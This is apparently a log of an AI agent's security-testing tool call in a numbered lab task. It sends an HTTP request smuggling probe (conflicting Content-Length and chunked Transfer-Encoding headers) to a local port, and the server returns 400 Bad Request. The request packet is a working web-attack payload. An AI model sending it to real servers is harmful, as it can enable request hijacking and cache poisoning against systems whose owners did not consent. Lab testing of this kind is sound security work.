# Tool Call Report: send_http_request_packet

## Basic Info

- **Tool**: send_http_request_packet
- **Task**: 1-21
- **Call ID**: 3Ig0FxM2zvEu1zQNpdZxxyd9XKb

## Parameters

Parameter generation took **7.77s**

### Raw AI Response

``````````
{
  "@action": "call-tool",
  "tool": "send_http_request_packet",
  "params": {
    "https": "no",
    "redirect-times": 0,
    "timeout-seconds": 10
  }
}

<|TOOL_PARAM_packet_JptIA|>
POST /post.php?id=EternalBlue HTTP/1.1
Host: 127.0.0.1:32798
Content-Length: 6
Transfer-Encoding: chunked
Connection: keep-alive

0

X
<|TOOL_PARAM_packet_END_JptIA|>
``````````

### Parsed Parameters (YAML)

``````````yaml
context-line: 3
https: "no"
match-request: "no"
packet: |-
    POST /post.php?id=EternalBlue HTTP/1.1
    Host: 127.0.0.1:32798
    Content-Length: 6
    Transfer-Encoding: chunked
    Connection: keep-alive

    0

    X
redirect-times: 0
timeout-seconds: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] HTTP REQ [POST] http://127.0.0.1:32798/post.php?id=EternalBlue
[info] 127.0.0.1:32798 is open
[info] response body size: 0
[info] dns cost: 131ns; connect time: 300.113µs; server time(firstByte arrival): 2.039115ms; total: 3.922281ms
[info] HTTP/1.1 400 Bad Request
[info] save req[size:140] to /home/djx/yakit-projects/temp/req-packet-2466335678.txt
[info] save rsp[size:486] to /home/djx/yakit-projects/temp/rsp-packet-1713386141.txt
``````````

## STDERR

(empty)
